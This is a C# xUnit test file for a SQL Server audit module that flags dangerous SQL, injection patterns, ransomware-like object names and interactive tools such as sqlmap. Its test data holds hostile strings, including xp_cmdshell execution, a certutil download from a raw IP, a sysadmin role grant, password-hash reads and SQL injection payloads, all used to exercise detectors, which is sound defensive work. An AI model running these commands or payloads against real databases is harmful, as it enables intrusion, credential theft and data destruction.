using ReportScheduler.Services.Monitoring.Audit;
using Xunit;

namespace ReportScheduler.Tests;

public class SuspicionRulesTests
{
    [Theory]
    [InlineData("EXEC master..xp_cmdshell 'whoami'", "cmdshell")]
    [InlineData("DECLARE @o int; EXEC sp_OACreate 'WScript.Shell', @o OUT", "ole")]
    [InlineData("SELECT * FROM OPENROWSET('SQLNCLI','Server=x;','SELECT 1')", "openrowset")]
    [InlineData("EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE", "configure")]
    [InlineData("EXEC sp_addsrvrolemember 'evil', 'sysadmin'", "priv")]
    [InlineData("SELECT name, password_hash FROM sys.sql_logins", "hashes")]
    [InlineData("EXEC xp_cmdshell 'certutil -urlcache -f http://1.2.3.4/a.exe a.exe'", "exfil")]
    [InlineData("WAITFOR DELAY '0:0:10'", "waitfor")]
    [InlineData("CREATE PROCEDURE p WITH ENCRYPTION AS SELECT 1", "encrypted")]
    [InlineData("EXEC('SELECT * FROM t WHERE a=' + @x)", "dynamic")]
    public void Dangerous_code_is_recognised(string sql, string rule) => Assert.Contains(SuspicionRules.ScanCode(sql), h => h.Rule == rule);

    [Theory]
    [InlineData("SELECT * FROM Users WHERE Name = '' OR '1'='1' AND Pw = ''", "sqli-tautology")]
    [InlineData("SELECT * FROM Orders WHERE Id = 5 OR 1=1", "sqli-tautology")]
    [InlineData("SELECT * FROM t WHERE a = 'x'; DROP TABLE Users--", "sqli-stacked")]
    [InlineData("SELECT Name FROM p WHERE id = 1 UNION SELECT NULL, @@version --", "sqli-union")]
    [InlineData("SELECT a FROM t UNION ALL SELECT table_name FROM INFORMATION_SCHEMA.TABLES", "sqli-union")]
    [InlineData("SELECT name FROM sysobjects WHERE xtype='U'", "sqli-enum")]
    [InlineData("SELECT * FROM t WHERE id=1 AND 1=(SELECT @@version)", "sqli-banner")]
    [InlineData("SELECT * FROM t WHERE a = '1' --' AND b = 'x'", "sqli-comment")]
    public void Injection_shapes_are_recognised(string sql, string rule) => Assert.Contains(SuspicionRules.ScanStatement(sql), h => h.Rule == rule);

    [Theory]
    [InlineData("SELECT o.Id, o.Total FROM Orders o WHERE o.CustomerId = @p0 AND o.Status = @p1")]
    [InlineData("SELECT a.Id FROM A a UNION SELECT b.Id FROM B b")]
    [InlineData("UPDATE Cart SET Qty = Qty + 1 WHERE Id = 7 AND OwnerId = 9")]
    [InlineData("SELECT * FROM Products WHERE Price > 5 OR Price < 1")]
    [InlineData("SELECT 'it''s fine' AS note")]
    public void Ordinary_application_statements_are_not_flagged_as_strong(string sql) =>
        Assert.True(SuspicionRules.Max(SuspicionRules.ScanStatement(sql)) < Sev.High);

    [Fact]
    public void A_hit_carries_the_matched_words_and_the_reason()
    {
        var h = Assert.Single(SuspicionRules.ScanCode("EXEC xp_cmdshell 'dir'"), x => x.Rule == "cmdshell");
        Assert.Equal(Sev.Critical, h.Severity); Assert.Equal("xp_cmdshell", h.Snippet); Assert.False(string.IsNullOrWhiteSpace(h.Why));
    }

    [Fact]
    public void Search_terms_are_found_case_insensitively_and_raise_a_high_flag()
    {
        var hits = SuspicionRules.ScanKeywords("select * from ZnodeBackup2 where ip = '203.0.113.7'", new[] { "znodebackup2", "203.0.113.7", "nothere" });
        Assert.Equal(2, hits.Count); Assert.All(hits, h => Assert.Equal(Sev.High, h.Severity));
    }

    [Theory]
    [InlineData("README_TO_DECRYPT", Sev.Critical)]
    [InlineData("pay_to_unlock", Sev.Critical)]
    [InlineData("PaymentTotal", null)]
    [InlineData("backdoor_users", Sev.High)]
    [InlineData("tmp1", Sev.Low)]
    [InlineData("ZnodeOrder", null)]
    [InlineData("Customers", null)]
    public void Object_names_are_judged(string name, Sev? expected) => Assert.Equal(expected, SuspicionRules.ScanName(name)?.Severity);

    [Fact]
    public void Error_log_lines_are_parsed()
    {
        var (u, r, c) = SuspicionRules.ParseLoginFailure("Login failed for user 'sa'. Reason: Password did not match that for the login provided. [CLIENT: 203.0.113.7]");
        Assert.Equal("sa", u); Assert.Equal("Password did not match that for the login provided", r); Assert.Equal("203.0.113.7", c);
        Assert.Equal((null, null, null), SuspicionRules.ParseLoginFailure("Something else entirely"));
    }

    [Theory]
    [InlineData("Microsoft SQL Server Management Studio - Query", true)]
    [InlineData("sqlmap/1.7", true)]
    [InlineData(".Net SqlClient Data Provider", false)]
    [InlineData("ReportScheduler", false)]
    [InlineData(null, false)]
    public void Interactive_tools_are_told_apart_from_application_drivers(string? program, bool expected) => Assert.Equal(expected, SuspicionRules.IsInteractiveTool(program));

    [Fact]
    public void Hostile_text_can_not_make_a_rule_run_away()
    {
        var evil = new string('\'', 60_000) + new string(' ', 20_000) + "OR" + new string('a', 20_000);
        var sw = System.Diagnostics.Stopwatch.StartNew();
        _ = SuspicionRules.ScanStatement(evil); _ = SuspicionRules.ScanCode(evil);
        Assert.True(sw.Elapsed < TimeSpan.FromSeconds(15), "rules took " + sw.Elapsed);
    }
}

public class SecurityInvestigatorInputTests
{
    [Fact]
    public void Search_terms_are_trimmed_deduplicated_and_limited()
    {
        var k = SecurityInvestigator.CleanKeywords(new[] { " a ", "A", "", "  ", "b" });
        Assert.Equal(new[] { "a", "b" }, k);
        Assert.True(SecurityInvestigator.CleanKeywords(Enumerable.Range(0, 30).Select(i => "t" + i)).Count <= 9);
    }

    [Fact]
    public void The_time_range_and_terms_are_validated()
    {
        var now = new DateTime(2026, 10, 25, 12, 0, 0);
        SecurityInvestigator.Validate(now.AddHours(-24), now, new[] { "x" });
        Assert.Throws<ArgumentException>(() => SecurityInvestigator.Validate(now, now, Array.Empty<string>()));
        Assert.Throws<ArgumentException>(() => SecurityInvestigator.Validate(now.AddDays(-100), now, Array.Empty<string>()));
        Assert.Throws<ArgumentException>(() => SecurityInvestigator.Validate(now.AddDays(-1), now, new[] { new string('x', 81) }));
        Assert.Throws<ArgumentException>(() => SecurityInvestigator.Validate(now.AddDays(-1), now, Enumerable.Range(0, 9).Select(i => "t" + i).ToArray()));
    }
}
